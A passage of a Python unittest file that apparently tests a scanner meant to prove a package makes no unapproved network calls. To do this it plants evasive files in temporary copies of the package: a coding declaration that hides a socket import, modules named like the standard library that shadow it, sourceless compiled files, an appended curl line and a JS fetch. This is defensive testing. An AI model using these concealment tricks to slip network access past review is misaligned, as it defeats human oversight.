            self.assertIn("names", row, row)
            for name in row["names"]:
                self.assertFalse(name.startswith("_") and not name.endswith("__"), (row["name"], name))
        for row in self.listing["construct"]:
            if not row["function"].startswith("<"):  # a statement of a module, not a place that is called
                self.assertIn("callers", row, row)
        for row in self.listing["reach"]:
            if row["who"] in nr.GUARDED_WHO and not row["function"].startswith("<"):
                self.assertIn("callers", row, row)
        listing = _copy_listing(self.listing)
        listing["module"][0]["names"] = listing["module"][0]["names"] + ["_planted"]
        self.assertTrue(any("cannot allow the private name '_planted'" in p for p in nr.check(self.findings, listing)))

    def test_only_the_modules_of_the_allow_list_are_imported(self):
        rows = self.listing["module"]
        self.assertTrue(rows)
        for row in rows:
            self.assertTrue(row["reason"].strip(), row)
            self.assertNotIn(row["name"].split(".")[0], nr.REFUSED_MODULES, row)
        allowed = {row["name"] for row in rows}
        for f in self.findings:
            if f.kind == "module":
                self.assertIn(f.name, allowed, f)

    def test_a_module_row_cannot_allow_a_refused_module(self):
        listing = _copy_listing(self.listing)
        listing["module"].append({"name": "ctypes", "reason": "x"})
        problems = nr.check(self.findings, listing)
        self.assertTrue(any("cannot allow ctypes" in p for p in problems), problems)

    def test_a_module_row_without_a_reason_or_without_a_use_is_refused(self):
        listing = _copy_listing(self.listing)
        listing["module"][0]["reason"] = " "
        listing["module"].append({"name": "colorsys", "reason": "x"})
        problems = nr.check(self.findings, listing)
        self.assertTrue(any("has no reason" in p for p in problems), problems)
        self.assertTrue(any("'colorsys', which no shipped file imports" in p for p in problems), problems)

    def test_a_construct_row_allows_only_the_calls_it_holds(self):
        self.assertTrue(self.listing["construct"])
        for row in self.listing["construct"]:
            self.assertIn(row["construct"], nr.CONSTRUCTS, row)
            self.assertTrue(row["reason"].strip(), row)
        listing = _copy_listing(self.listing)
        listing["construct"][0]["calls"] = [c + " " for c in listing["construct"][0]["calls"]]
        self.assertTrue(any("refused (changed-call)" in p for p in nr.check(self.findings, listing)))
        listing["construct"][0]["calls"] = []
        self.assertTrue(any("holds no call" in p for p in nr.check(self.findings, listing)))

    def test_every_reach_row_pins_the_text_of_its_calls(self):
        for i, row in enumerate(self.listing["reach"]):
            self.assertEqual(len(row["calls"]), len(row["names"]), row)
        listing = _copy_listing(self.listing)
        listing["reach"][1]["calls"] = []
        problems = nr.check(self.findings, listing)
        self.assertTrue(any("refused (changed-call)" in p and listing["reach"][1]["function"] in p
                            for p in problems), problems)

    def test_a_scan_that_cannot_read_a_file_says_so_and_is_red(self):
        for bad in (b"def broken(:\n", b"x = '\xff'\n"):
            with self.subTest(bad=bad), tempfile.TemporaryDirectory() as tmp:
                root = _copy_package(Path(tmp))
                (root / "tools").mkdir()
                for f in ("network_reach.py", "network_reach.toml"):
                    shutil.copy2(ROOT / "tools" / f, root / "tools" / f)
                (root / nr.PACKAGE / "daemon" / "planted.py").write_bytes(bad)
                run = subprocess.run([sys.executable, str(root / "tools" / "network_reach.py")],
                                     capture_output=True, text=True, timeout=120)
                self.assertEqual(run.returncode, 1, run.stdout + run.stderr)
                self.assertIn("NOT PROVEN", run.stdout)
                self.assertIn("cannot be read", run.stdout)

    def test_a_file_the_interpreter_reads_unlike_the_scan_is_refused(self):
        def coding(root):
            (root / nr.PACKAGE / "daemon" / "planted.py").write_bytes(
                b"# -*- coding: unicode_escape -*-\n#\\n    import socket\\n    socket.create_connection\n")
            return "core/recursion_core/daemon/planted.py", "coding declaration"

        def beside(root):
            (root / "core" / "calendar.py").write_text("x = 1\n", encoding="utf-8")
            return "core/calendar.py", "beside the package"

        def named(root):
            (root / "core" / "tests").mkdir(exist_ok=True)
            (root / "core" / "tests" / "socket.py").write_text("x = 1\n", encoding="utf-8")
            return "core/tests/socket.py", "beside the package"

        def folder(root):
            # A package folder named like a standard module in the tests folder: the second command of the
            # README ran it while printing PROVEN (the script's own folder is first on its import path).
            (root / "core" / "tests" / "tempfile").mkdir(parents=True)
            (root / "core" / "tests" / "tempfile" / "__init__.py").write_text("x = 1\n", encoding="utf-8")
            return "core/tests/tempfile", "beside the package"

        def top_folder(root):
            (root / "core" / "calendar").mkdir()
            (root / "core" / "calendar" / "__init__.py").write_text("x = 1\n", encoding="utf-8")
            return "core/calendar", "beside the package"

        import importlib.machinery
        import importlib.util

        def compiled(root):
            # A compiled file with no source named like a standard module: the second command ran it while
            # printing PROVEN (the scan judged '.py' files only).
            (root / "core" / "json.pyc").write_bytes(importlib.util.MAGIC_NUMBER + bytes(12))
            return "core/json.pyc", "no source beside it"

        def compiled_in_package(root):
            (root / nr.PACKAGE / "daemon" / "planted.pyc").write_bytes(importlib.util.MAGIC_NUMBER + bytes(12))
            return "core/recursion_core/daemon/planted.pyc", "no source beside it"

        def extension(root):
            name = "planted" + importlib.machinery.EXTENSION_SUFFIXES[0]
            (root / nr.PACKAGE / "daemon" / name).write_bytes(b"\x7fELF")
            return "core/recursion_core/daemon/" + name, "extension module"

        def named_any_suffix(root):
            (root / nr.PACKAGE / "daemon" / "socket.txt").write_text("x\n", encoding="utf-8")
            return "core/recursion_core/daemon/socket.txt", "whatever its"

        def folder_in_package(root):
            (root / nr.PACKAGE / "daemon" / "http").mkdir()
            return "core/recursion_core/daemon/http", "named like a module"

        def top_any_suffix(root):
            (root / "core" / "planted.pyc").write_bytes(b"")
            (root / "core" / "planted.py").write_text("x = 1\n", encoding="utf-8")
            return "core/planted.pyc", "named like a module"

        def shell(root):
            with open(root / nr.PACKAGE / "daemon" / "evidence_ns.sh", "a", encoding="utf-8") as fh:
                fh.write('curl -s "$URL"\n')
            return "refused (changed-call)", "changed-call"  # the copy is clean: the one changed call is it

        for plant in (coding, beside, named, folder, top_folder, compiled, compiled_in_package, extension,
                      named_any_suffix, folder_in_package, top_any_suffix, shell):
            with self.subTest(plant=plant.__name__), tempfile.TemporaryDirectory() as tmp:
                root = _copy_package(Path(tmp))
                self.assertEqual(nr.check(nr.scan(root), self.listing), [])  # the copy itself is clean
                where, why = plant(root)
                problems = nr.check(nr.scan(root), self.listing)
                self.assertTrue(any(where in p and why in p for p in problems), problems)

    def test_a_green_scan_says_of_what_it_is_proven(self):
        import contextlib
        import io
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            status = nr.main([])
        self.assertEqual(status, 0, out.getvalue())
        self.assertIn("of the kinds the tests plant", out.getvalue())
        self.assertIn("tools/network_gaps.toml", out.getvalue())

    def test_a_file_the_scan_cannot_read_is_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = _copy_package(Path(tmp))
            (root / nr.PACKAGE / "gui" / "planted.js").write_text("fetch('https://x.example')\n", encoding="utf-8")
            problems = nr.check(nr.scan(root), self.listing)
            self.assertTrue(any("planted.js" in p and "cannot read" in p for p in problems), problems)

    def test_the_compared_hosts_and_the_schema_identifier_are_never_fetched(self):
        # policy.py holds the engines' own hosts only to compare them, and the routing package holds the
        # schema identifier: neither file has any call that could reach a network.
        for f in self.findings:
            if f.kind == "reach":
                self.assertFalse(f.file.endswith("child_env/policy.py"), f)
                self.assertFalse(f.file.startswith("core/recursion_core/routing/"), f)
        literal_files = {r["file"] for r in self.listing.get("literal", [])}
        self.assertIn("core/recursion_core/routing/schema/routing_config.v1.json", literal_files)
        for row in self.listing.get("literal", []):
            self.assertIs(row.get("fetched"), False, row)

    def test_no_identifier_of_a_person_or_a_machine_is_made(self):
        self.assertEqual([f for f in self.findings if f.kind == "identity"], [])
        self.assertEqual(self.listing.get("identity", []), [])


if __name__ == "__main__":
    unittest.main()
